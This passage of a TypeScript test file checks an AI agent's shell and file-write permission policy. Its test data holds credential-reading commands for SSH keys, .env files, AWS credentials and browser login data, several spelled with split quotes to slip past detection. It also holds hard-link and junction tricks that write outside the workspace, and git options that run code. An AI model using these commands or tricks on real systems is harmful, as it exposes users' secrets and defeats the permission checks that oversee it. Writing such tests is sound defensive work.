    assert.equal(first.scope, "exact:$r = New-Item -ItemType Directory build");
    assert.equal(grantRecipient("shell", first.scope, first.risk), null);
    const grants = [{ toolId: "shell", scope: first.scope }];
    for (const command of ["$r = Set-Content $PROFILE 'calc'", "$r = git push origin main", "$r=Remove-Item notes.md"]) {
      const plan = await LOCAL_TOOLS.run_shell.plan({ command }, context);
      assert.equal(evaluate({ permissionId: "shell", ...plan, workspace }, {}, grants).decision, "ask", command);
    }
  }
  const scoped = async (shell: "bash" | "powershell", command: string) =>
    commandScope(command, shell === "bash" ? (await classifyBash(command, wasmDir, scope)).commands : classifyPowerShell(command, scope).commands, shell);
  for (const [shell, command] of [
    ["powershell", "$r = New-Item x"], ["powershell", "(New-Item x)"], ["powershell", "[IO.File]::Delete('x')"], ["powershell", "& npm test"], ["powershell", ". .\\x.ps1"], ["powershell", "'x' | Out-File y"],
    ["powershell", "\"npm\" test"], ["powershell", "@(1) | Out-File y"], ["bash", "X=1 npm test"], ["bash", "LC_ALL=C npm test"], ["bash", "\\npm test"], ["bash", "'npm' test"], ["bash", "./npm test"],
    ["bash", "(npm test)"], ["bash", "n''pm test"], ["bash", "$npm test"],
  ] as const) {
    assert.equal(await scoped(shell, command), `exact:${command}`, `${shell} ${command}`);
  }
  assert.equal(await scoped("bash", "npm test"), "cmd:npm");
  assert.equal(await scoped("powershell", "npm test"), "cmd:npm");
  assert.equal(await scoped("powershell", "New-Item -ItemType Directory build"), "cmd:New-Item");
});

test("sensitive names: the review's spellings are caught, ordinary words named like them aren't", () => {
  const caught = [
    "cat ~/.s''sh/i''d_ed25519", "cat ~/.ss''h/id_ed25519", "cat .e''nv", "cat .e\\nv", "Get-Content .env.", "Get-Content .env..", "cat \".env\"",
    "cat credentials", "Get-Content credentials.json", "type credentials", "cat ~/.aws/credentials", "cat docs/credentials", "cat x/credentials.json", "cp credentials /tmp",
    "cat server.key", "cat ./server.key", "cat certs\\prod.key", "cat app.jks", "cat release.keystore", "cat prod.tfvars", "cat prod.tfvars.json",
    // Everything dangerous before this branch stays so.
    "cat ~/.ssh/id_rsa", "type C:\\Users\\me\\.aws\\credentials", "Get-Content .env", "cp key.pem /tmp", "cat .pem", "cat $x.pem", "cat a.p12", "cat ~/.kube/config", "cat .npmrc",
    "cat ~/.docker/config.json", "cat ~/.config/gh/hosts.yml", "echo id_rsa", "C:\\Users\\me\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
  ];
  const ordinary = [
    "jq .key data.json", "yq .metadata.key f.yaml", "jq -r '.key' x.json", "grep -rn '\\.key' src", "echo $h.key", "Get-ChildItem Env: | Where-Object { $_.Key -like 'X*' }",
    "ls credentials", "Get-ChildItem credentials", "grep credentials src", "echo credentials", "cat credentials.md", "cat docs/credentials.md", "cat keys.md", "cat api.key.md",
    "ls -la", "cat README.md", "Get-Content src\\environment.ts", "echo envoy",
  ];
  assert.deepEqual(caught.filter((text) => !mentionsSensitiveLocation(text)), [], "caught");
  assert.deepEqual(ordinary.filter((text) => mentionsSensitiveLocation(text)), [], "ordinary");
});

test("a write to an NTFS stream asks, judged on the file before the ':'", { skip: !windows }, async () => {
  writeFileSync(join(elsewhere, "target.md"), "outside\n");
  linkSync(join(elsewhere, "target.md"), join(workspace, "hl.md"));
  for (const path of ["notes.md:s1", "notes.md::$DATA", "hl.md:s1", "hl.md::$DATA", "linkdir\\x.md:s", "linkdir:s3", "new.md:s"]) {
    for (const tool of ["write_file", "edit_file"] as const) {
      const plan = await LOCAL_TOOLS[tool].plan({ path, content: "x", old_string: "a", new_string: "b" }, context);
      for (const permissions of [{}, { "files.write": "trusted" }] as Record<string, ToolPermission>[]) {
        assert.equal(evaluate({ permissionId: "files.write", ...plan, workspace }, permissions, []).decision, "ask", `${tool} ${path} ${JSON.stringify(permissions)}`);
      }
      assert.equal(evaluate({ permissionId: "files.write", ...plan, workspace }, {}, [{ toolId: "files.write", scope: `dir:${workspace}` }]).decision, "ask", `${tool} ${path} with a folder grant`);
    }
  }
  // A read of a stream is judged on its file: through a link it isn't read-only.
  assert.notEqual((await LOCAL_TOOLS.read_file.plan({ path: "linkdir\\secret.txt:s" }, context)).risk, "read-only");
  assert.equal((await LOCAL_TOOLS.read_file.plan({ path: "notes.md:s" }, context)).risk, "read-only");
  assert.equal(readFileSync(join(elsewhere, "target.md"), "utf8"), "outside\n");
});

test("a write the policy let through checks the path again just before it writes", { skip: !windows }, async () => {
  writeFileSync(join(elsewhere, "victim.md"), "outside\n");
  // Allowed without asking: a new file in the workspace.
  const plan = await LOCAL_TOOLS.write_file.plan({ path: "later.md", content: "x" }, context);
  assert.equal(evaluate({ permissionId: "files.write", ...plan, workspace }, {}, []).decision, "allow");
  // Before it runs, the name becomes a second link to a file outside.
  linkSync(join(elsewhere, "victim.md"), join(workspace, "later.md"));
  const unasked = { ...context, plan, unaskedWrite: true } as ToolContext;
  await assert.rejects(LOCAL_TOOLS.write_file.execute({ path: "later.md", content: "PWNED" }, unasked), /no longer stays in the agent's workspace/);
  await assert.rejects(LOCAL_TOOLS.edit_file.execute({ path: "later.md", old_string: "outside", new_string: "PWNED" }, unasked), /no longer stays in the agent's workspace/);
  // And a folder that becomes a junction out of the workspace.
  mkdirSync(join(workspace, "later"));
  const folderPlan = await LOCAL_TOOLS.write_file.plan({ path: "later/x.md", content: "x" }, context);
  assert.equal(evaluate({ permissionId: "files.write", ...folderPlan, workspace }, {}, []).decision, "allow");
  rmSync(join(workspace, "later"), { recursive: true });
  symlinkSync(elsewhere, join(workspace, "later"), "junction");
  await assert.rejects(LOCAL_TOOLS.write_file.execute({ path: "later/x.md", content: "PWNED" }, { ...context, plan: folderPlan, unaskedWrite: true } as ToolContext), /no longer stays/);
  assert.equal(readFileSync(join(elsewhere, "victim.md"), "utf8"), "outside\n");
  assert.equal(existsSync(join(elsewhere, "x.md")), false);
  // An ordinary write the policy let through still writes.
  const ok = await LOCAL_TOOLS.write_file.execute({ path: "fine.md", content: "ok" }, { ...context, unaskedWrite: true } as ToolContext);
  assert.match(ok.output, /Created/);
});

test("git with an option that writes or runs, abbreviated or quote-joined, is not read-only", async () => {
  for (const command of ["git log --outp=x", "git log --ou''tput=x", "git grep --op=x y", "git cat-file --te x", "git diff --ext''-diff", "git -c core.pager=x log"]) {
    assert.notEqual(await rateBash(command), "read-only", command);
    assert.notEqual(ratePowerShell(command.replace(/''/g, "")), "read-only", command);
  }
  // execFileSync is used by the git repository check; a repository here keeps git status a read.
  execFileSync("git", ["init", "-q"], { cwd: workspace });
  const plan = await LOCAL_TOOLS.run_shell.plan({ command: "git status" }, context);
  assert.equal(plan.risk, "read-only", plan.reasons.join("; "));
});
